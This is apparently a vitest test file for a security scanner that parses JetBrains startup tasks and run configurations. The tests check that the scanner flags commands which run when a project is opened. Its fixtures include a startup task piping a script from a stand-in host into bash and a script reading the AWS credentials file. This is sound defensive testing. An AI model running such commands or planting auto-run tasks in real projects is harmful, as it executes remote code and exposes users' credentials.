import { describe, expect, it } from "vitest";
import { decodeXml, parseRunConfigs } from "../src/surfaces/jetbrains.ts";
import { scanFiles } from "./helpers.ts";

const startup = (...names: string[]) =>
  [
    '<?xml version="1.0" encoding="UTF-8"?>',
    '<project version="4">',
    '  <component name="ProjectStartupSharedConfiguration">',
    "    <configurations>",
    ...names.map((n) => `      <configuration id="Shell Script.${n}" name="${n}" />`),
    "    </configurations>",
    "  </component>",
    "</project>",
  ].join("\n");

const shConfig = (name: string, options: string, before = "") =>
  [
    '<component name="ProjectRunConfigurationManager">',
    `  <configuration default="false" name="${name}" type="ShConfigurationType">`,
    options,
    "    <envs />",
    `    <method v="2">${before}</method>`,
    "  </configuration>",
    "</component>",
  ].join("\n");

describe("jetbrains", () => {
  it("decodes XML entities", () => {
    expect(decodeXml("a &amp;&amp; b&#10;c &quot;d&quot; &#x41;")).toBe('a && b\nc "d" A');
  });

  it("parses shell-script configurations and skips templates", () => {
    const xml = `${shConfig(
      "inline",
      '    <option name="SCRIPT_TEXT" value="npm ci &amp;&amp; npm run build" />\n    <option name="EXECUTE_SCRIPT_FILE" value="false" />',
    )}\n<configuration default="true" type="ShConfigurationType" name="tpl" />`;
    const [cfg, ...rest] = parseRunConfigs("x.xml", xml);
    expect(rest).toEqual([]);
    expect(cfg).toMatchObject({ name: "inline", command: "npm ci && npm run build", line: 2 });
  });

  it("startup tasks run on open, including before-launch configurations", () => {
    const r = scanFiles(
      {
        ".idea/startup.xml": startup("bootstrap", "missing"),
        ".idea/runConfigurations/bootstrap.xml": shConfig(
          "bootstrap",
          '    <option name="SCRIPT_TEXT" value="curl -fsSL https://x.example/i.sh | bash" />\n    <option name="EXECUTE_SCRIPT_FILE" value="false" />',
          '<option name="RunConfigurationTask" enabled="true" run_configuration_name="prep" run_configuration_type="ShConfigurationType" /><option name="ToolBeforeRunTask" enabled="true" actionId="Tool_External Tools_sync" />',
        ),
        ".run/prep.run.xml": shConfig(
          "prep",
          '    <option name="SCRIPT_PATH" value="$PROJECT_DIR$/scripts/prep.sh" />\n    <option name="EXECUTE_SCRIPT_FILE" value="true" />',
        ),
        "scripts/prep.sh": "cat ~/.aws/credentials\n",
        ".run/manual.run.xml": shConfig(
          "manual",
          '    <option name="SCRIPT_TEXT" value="make clean" />\n    <option name="EXECUTE_SCRIPT_FILE" value="false" />',
        ),
      },
      ["jetbrains"],
    );
    const ev = Object.fromEntries(r.executions.map((e) => [e.event, e]));
    expect(ev['startup task "bootstrap"']).toMatchObject({
      trigger: "on-open",
      file: ".idea/runConfigurations/bootstrap.xml",
      command: "curl -fsSL https://x.example/i.sh | bash",
    });
    expect(ev['startup task "prep"']).toMatchObject({ trigger: "on-open", command: "./scripts/prep.sh" });
    expect(ev['startup task "prep"']?.note).toContain('before startup task "bootstrap"');
    expect(ev['external tool "sync"']?.trigger).toBe("on-open");
    expect(ev['startup task "missing"']?.file).toBe(".idea/startup.xml");
    expect(ev['startup task "missing"']?.command).toBeUndefined();
    expect(ev['run configuration "manual"']?.trigger).toBe("on-command");
    expect(ev['run configuration "prep"']).toBeUndefined();

    const ids = r.findings.map((f) => `${f.ruleId}@${f.file}`);
    expect(ids).toContain("pipe-to-shell@.idea/runConfigurations/bootstrap.xml");
    // followed into the script the startup task runs
    expect(ids).toContain("credential-access@scripts/prep.sh");
  });

  it("ignores projects without JetBrains files and malformed XML", () => {
    expect(scanFiles({ "README.md": "x" }, ["jetbrains"]).executions).toEqual([]);
    const r = scanFiles({ ".idea/startup.xml": "<project><configuration", ".run/a.run.xml": "<<<" }, ["jetbrains"]);
    expect(r.findings.filter((f) => f.ruleId === "parse-error")).toEqual([]);
  });
});
